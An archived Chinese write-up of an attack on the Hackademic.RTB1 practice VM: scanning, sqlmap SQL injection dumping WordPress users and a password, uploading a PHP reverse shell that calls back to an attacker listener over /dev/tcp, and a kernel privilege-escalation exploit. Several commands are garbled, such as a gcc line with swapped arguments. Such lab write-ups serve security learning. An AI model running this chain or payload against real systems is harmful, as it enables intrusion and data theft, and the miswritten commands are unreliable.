---
title: Hackademic.PTR1靶机渗透
author: Tubby Little Hero
blog_name: Tubby Little Hero
blog_url: https://tubby-little-hero.github.io/
source_url: https://tubby-little-hero.github.io/2026/02/21/Hackademic.PTR1%E9%9D%B6%E6%9C%BA%E6%B8%97%E9%80%8F
published_at: '2026-02-21'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- web渗透
- 实战
summary: 靶机渗透
license: 版权归原作者所有
content_hash: sha256:540383ef0f03ca6c39d7d256dcc2aa497d767e5a866364b8cfe1c8830e7e5176
---

> **原文标题**：Hackademic.PTR1靶机渗透
> **作者 / 博客**：Tubby Little Hero（[Tubby Little Hero](https://tubby-little-hero.github.io/)）
> **原文链接**：<https://tubby-little-hero.github.io/2026/02/21/Hackademic.PTR1%E9%9D%B6%E6%9C%BA%E6%B8%97%E9%80%8F>
> **发布日期**：2026-02-21 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Hackademic.RTB1靶机渗透测试

## 是一个打包好的镜像

打开虚拟机选择我已移动虚拟机，不然没有网

## 信息收集

### 1.1 用 `arp scan -l` 扫描网段存活的主机

找到目标靶机：`192.168.5.140`

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YTgwMjIyN2JkYTdkZDljOTgyMjQwNGI3OThmYzJkYmRfV0ZDMlhoaWlHdVRTQWY3ZURmRW5MS09xMXBVM1d1NVNfVG9rZW46UmtWYmJMS2Jhb2lwYnd4U0tZbmNqYXFoblFoXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

### 1.2 用 nmap 扫描开放端口的服务和版本

### 1.3 dirb 扫描目录

用 `dirb http//:192.168.5.140/`扫描扫不出来什么东西

要用 `dirb http//:192.168.5.140/Hackademic.RTB1` 扫描二级目录

`http://192.168.5.140/Hackademic_RTB1/wp-admin/` 这个目录应该是有用的

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NTZiMTg5MDE4YmJkNjdmODA3MzYxNGMxYmMxZjFlYzNfanN5bVRMbllVSmVxYzZ6SjdpOHR1OElVY043bHJWR0lfVG9rZW46SVV6dmJrT2Zob1J0OWp4U0dCNGNLTlA2bk5nXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

## 漏洞利用

### 2.1 xmlrpc 目录

但是页面提示只能 post请求

```
curl -x POST ``http://192.168.5.140/Hackademic_RTB1``/xmlrpc.php
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZGVmOWY5OTQ2OWI3ZjYwYWQ2YzU2MDExN2VlNjM0NzdfSDI2T1ZUTmtxNVVoY2hOWWFBS253VWQ3MnV1cVVTQXVfVG9rZW46QWxZVmJ4Q1dIb1ZkSVB4ZVU4SWMyOUt5bmxoXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

用 msfconsole 做进一步的渗透测试

但是返回的结果显示这个页面没有实际的功能

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=N2RlMzQ5M2U1MjBlOTJjOGE1NzJlN2UwM2MwZjIwNWVfMUxGeWdsbzNxenNFdUI0Y215VEJsaGpDamp3U0hqTG5fVG9rZW46V2ZGMWJJSzlqbzVUeDl4MllBcmM5QlB5bkRmXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

### 2.2 sql 注入（get）

`http://192.168.5.140/Hackademic_RTB1/?cat=1` 这个页面很明显的有一个 `?cat=1` 看起来像是 sql注入点

我们使用`sqlmap` 进行测试

```
sqlmap -u "``http://192.168.5.140/Hackademic_RTB1/?cat=1``"
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjA0MjgwODA4OGYwZmVlNzFlZDUwMjZkOGIzNzJlNmRfRWdrWFpON1dPZXVrRm1Da1c3cEtrTWdqaHE2MkR0WFNfVG9rZW46RE9UWWJoZnpzb1p5Rm54Y25qbGN2ajhNblhnXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

结果显示确实存在 sql 注入

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MWQ5OWVkNGFiOWM3NzZlZTI4NDY0ZmM1MjIyM2I1YmNfOGxlV3M1eXdJOE5XVGRxdjFpejZBWGJKMWRmUURoQnVfVG9rZW46S3JNS2JmQXR0b3Uya3h4V0pNWWNUMUtmbmVlXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

尝试爆表

```
sqlmap -u "``http://192.168.5.140/Hackademic_RTB1/?cat=1``" -dbs
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MmE0YmZkODJiNWViOTA1ZjgzZmYwYWI1ZTNmODA2YmJfSVVHZEJ2WkpwcXAwcXdDNXpiZHVwNDZGMFZlc1ZncFpfVG9rZW46SURuZmJmOFQxb21oOWl4QmwzMGNadFllbldkXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

```
sqlmap -u "``http://192.168.5.140/Hackademic_RTB1/?cat=1``"-D wordpress --tables --batch
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjA1Y2FlZmQzMTFiM2Q4NzEzMGY4ZjA5OGNiMTMyMWNfRDdMMEpiQjdmcFoxM0dhbUYwR1lpSVdFaW5qWGZLWFdfVG9rZW46WThBTGJzczlRb0tnQ054enlTemNKSWdDbnRlXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjA3OGM2NjI3OWI0ODg4YjViNmJiMDA4NTFiMzEyOWZfVWFqdmg1b1VHVVpoYkx2WlBuYUtQSHA4R25JbjFVMGNfVG9rZW46SFRTOGJ4U0Q5bzlVRmN4NTdYUWNBd2VsbmZlXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

```
sqLmap -u "``http://192.168.5.140/Hackademic`` RTB1/?cat=1" -C user l0gin,user pass -D wordpress -T wp-users --dump -batch
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTk0NmFhZTBmOTE1MzZmZDA4YzI3MWFiOWQ1NzBjNGJfbjZiS1Q3RFRlNWVPOHBvMG9wdUZUR1VkREZ1OHprNmxfVG9rZW46UHVUUWJ4Qzhhb0J5TFd4bmRQQWNJMlp5bmJCXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NGI2YmEyMDdjNjc0NjdmMjljZTA4ZWRmYmExNWNhZWVfMklsSmxGYVUyclhHQnhET2kzaFRrbktKWUVPYzgzYXBfVG9rZW46UXQ5VmJaNHJjb1gxSEp4elhuUmNwS2xrbjI5XzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

获得了所有的用户

经过尝试之后发现

`GeorgeMiLLer:q1w2e3` 这个用户的权限最高

用这个用户登录

### 2.3 RCE

在登录进去的后台里面有一个文件上传的模块可以修改

我们把允许上传的文件后缀加一个 `.php`

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ODUwNGViOTAzMjE3MTQ1NGRiZTAwMGFlZWM1N2IxNzJfM2xvTXl5RWxmU0xqUFpuMnJVTnV5YnViM2tmTWtrdWhfVG9rZW46R1ZlTGJ1Vm1pb214cW54Y3dBdmNaa21ObkNiXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

然后上传一句话木马

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.168.5.130/4444 0>&1'");?>
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MGQ0Mjc5MzdiZjRlMzVjMGIxMzM5MzYwNWZiZTY0NmJfV013cWtrc0pGNERPN3ZER3Z3TnBYWGhTOXFGWWdibFRfVG9rZW46UVBXeGJSWEFib1ZIcFd4VkJ5dWNRZGdhbkRoXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjE0ZDRlZmVkNDViZTFiODZlYjJmZjNkODZiMjE4NTNfNnJBdDE0c1hNamtBblBBcFNBaFdNODhvSzMxZnkxUTBfVG9rZW46UU10bWIwTDd3b3pYMHJ4ZGhyb2NtV3dobnJoXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

在上传文件的目录里面找到他

在kali里面开一个监听

然后点击运行

```php
nc -lvnp 4444
```

成功监听到

并建立严格的 tty 交互终端

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OWRiNzM5ZDhjZTA5NDc1OThiNTMzNmUwYWYzN2I5ZTVfQTVjaFV1MHVLbjZ4VzI1R0M5bUZZT2lxN1pzMGdvcmxfVG9rZW46QmxiRWJVU2RLb0FWTUR4elFVVWN4MzFrbjRjXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

### 2.4 内核提权

用 `uname -a` 得到内核版本

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NjAxMTExOGIxNjI1NDE0MGVkNTNmMzVmMzNkZWM5MDdfOUZjSEpXbEdXRGJLQkR2VFI4YWI0M2U0R2NjR2FkOVJfVG9rZW46WkZYVWJTY1dqb084dWN4YmFvVWM3anNXbmNlXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

用

```
searchsploit linux 2.6.3
```

搜索可利用的漏洞脚本

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MmE5MjVjZGI1MWQxZjlhMmNhZDM0NmYxZmJkZDU1NDhfMVRaWm1xT3Y5cXdjcndlZ3hyZnBqTW1JVkJIRWFnYzFfVG9rZW46UDdiTmIwVnA2b0dCVHR4cDc3RGNScXdybk1kXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

经过不断的尝试，最终确定可以利用的脚本

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MGM4Y2ZmODY0OTAyNDk2MzQ4NWQzMGJjMWI2ZTM2NjRfVkpxeWdmZ2ZGdlYzc0R1d0NSZmE1Uk05WGZTR2JDcVVfVG9rZW46Sm9MeWJIazVHb1VMamJ4VXl3QWNTUGdDbm9nXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

把它扒下来

```php
locate linux/local/15285.c
cp /usr/share/exploitdb/exploits/linux/local/15285.c ./
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjhhNGQ3YzhlMmFmNDZkNDRkODVhZWU4NzBhOGQ1MjdfWERLdnRHd2NuZVRjTWtkNFlBY09sMUZxRnF1N3g0dFBfVG9rZW46R3MyRWJYSWhzb3JMMmJ4cVFCaWNSeTdKbnpRXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

建立一个 http 服务 把木马传上去

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OTNiMmVmZTc2ZmYxNzk1MzliYzAwNTE3OTAzMThhNjRfMTgzV29YakNnZWtsRnZCNEdhV0RGNkh1Z2s0MjVGRDVfVG9rZW46TVNRM2IzZW5GbzJWR2Z4MkNSYmNGN1FLbjdjXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDA3ZDRiMTNlZjEyZjhmYmU2YzViOTQ1ZTU0ZTRhMTNfbmJQMGU0ems4RGFFV0lkVkxEdkZMbmUwcU10RHpCYVNfVG9rZW46SGJpYWJwakNQb3ZqMmZ4VnY4c2NCYklhblRjXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

```php
gcc -o 15285.c exp
chmod +x exp
./exp
```

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ODQ1ODY3MDY4MjdkYjc1MjhmOTQ5ZDI2YWEzOTlmNTJfYkdCYUdRZVBqZFJJbHVWMXcwQ2liZFNvNTR0RVJYMG1fVG9rZW46R2hYNWJmanFPb1dBSVl4SGRDNmM5ekxBbmhiXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

`

成功提权

完成最后的任务

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MGZkYjZhMWE3MjE1ZWE5OGIwZTI4MGRjNzMwNGIxYzBfSndoUHpYQXRzU2h4ekRmMFhLaEQwNFlFaEx3WGdqVGlfVG9rZW46WEVRa2IwcVpLb0FoV1V4TVNaRmNad1htbnpjXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

### 2.5 xss

#### 存储型xss

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MDI2NTQ1MzI1YWM4ZDQyYzRhMmI3NjRkMTNkZDE2YWJfZGhmNVJrWk1rT1FJVTFjRHljSXA5bHNwTVJzYWpFRUFfVG9rZW46SnVMY2Jtcmhqb2dJd2d4djBuTGNPZTdEbndoXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZGMyY2ZmZGFkOTY4YWQwOTE1YzkxY2Q1NjA3ZmU1ZGNfM1g3OGQ1SW5INk96U3Y1MlVuU1l1WHZ5c05nWEI3a3RfVG9rZW46WWVZc2JUNVJhb083OE14TUxxZ2N5eVhLbmljXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

#### 存储型xss

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZDA0NWM5NzA0YzMwOWM0ZDQzOTZkMjVmYTQ1ZTkwNGNfV1NLd1d0TG9jM2dma0ZNNFZkeHU0Mmw4RWZBWFFSTGNfVG9rZW46WWZKa2JTdnp5b1VLelR4NHNBaWNLSHJxbmxmXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NzI2ZWRmNzExZjJkZWVhNjg3ZDUzNjQwMjUwM2Y5YTZfOEZTbEw5WWtrS0ZOYXExU1pma3ZqTHJtZ0JOS0kzdUxfVG9rZW46THpNRWJDWmVnb0twRFF4bTJZQmM4YXJVbmxiXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

#### 存储型xss

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDM5MjdiOTBiYzY3ZjZlMTllNGNkOGNkNWU3NTU5NTlfTlExMXRtakNUZGFEbVVmYThkdWlRRmtqMDAyUUFBVU9fVG9rZW46RkxWT2JqT0lsbzFQZkJ4b0syNGNRR2NHbndiXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NzMxZDQ1ZDE0M2EyYTM1MDMxNjJkY2FjZWMyYjM0MTRfTlpLMnNQRUJkUURMSHRaY3B0eXY2VFJhM1hUd3FYRnlfVG9rZW46VmJyT2I3d01lb0g0OUN4VjI3aGNZdjVYbnplXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDk0Mzg2NGZlMWU0ZDMwMDU5NjgxNTExNjllNTUyNzZfZVBEdVVZTjJOR3N5QVBWV1NtYUh1UVMyMVRqUjR6cGJfVG9rZW46UzZuSGJUMkZ4b2xTMTV4NzZ0d2NWRkJUbktoXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

#### 存储型xss

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZjNiYzZhOWU0Y2Y5ZTI4ODM2OTUyNTVjYjY1NjRiZTVfSDc5SGIyZGVnV0lLTHNqMHFqSjEzejRwNUdUMjNxVTRfVG9rZW46VmJFT2JkUTZ5b09CTnB4U0VyMmNXRDEzbmNoXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NzBkM2M5N2Q2ZjQ2YTdkYzhkNDMzNTNlMWQzMGE5YjNfUklGVzEwOEpZS2dnNzZ5ZEx5QXI4VHlnNnRVMVRxanpfVG9rZW46Tll3eWI5ZGFzb1lkSU94WG1PdWN1TE1Lbk1nXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

#### 存储型xss

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NTU1NWVkMDBkODYwMmFiYWFjNjUxNmFhZGMxYjkzYjRfTUY1alUxbmFTNUJXb2ZucDIyRllwMHdlU3lMNGtocHNfVG9rZW46VUluSGJjZHBEb3dUNmx4Wk1CTmNjSVVDbldlXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=N2M2Y2ZjODg2NWIyNTEzYmUzNmFiZmQ2MjUyZjAwZmZfWk9pem1KTTExUFFiT0JBcVpSN1lDc1Q3TmhLeTFQVTJfVG9rZW46WUZGR2JNM1Y0b05pazB4b01zemNmWDFkbjVmXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

#### 存储型xss

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Mjk4NDQ0Y2JmNjcxMWMxMjcwNzgwYTY1OGM4Mjk4ZGFfd2dpbWs1ODdzV0ZvV29MNmVOOGJ3NmlmSW0wenBnYk1fVG9rZW46VXNzMGI2TmJRb2RSR3V4WHJ5TmNwT0pGbjFkXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NmU1ZmYyYjkyMTdkNmMwMmM2MmZmYzE2NTUyYzAyZjFfTEJBQ3Vka0x1Sk5PaUdpS21DV0hHTVdrdG13ejVhb3pfVG9rZW46SWJ0NWJpa2tXbzVTdmR4cDFKNWNRSUtObmV1XzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Nzg4ODFmNzlmMjcwODI2YmQ3NzdjZTZkNWRlMDdlM2NfYkZoWmRITXFVQzFzMnlaTzBiQXRnZUZaUTNic1ZwSEhfVG9rZW46WVV6emJHelVKbzlUb1J4TjNDRmNDVVB1bmhkXzE3NzM5MTgxMDc6MTc3MzkyMTcwN19WNA)
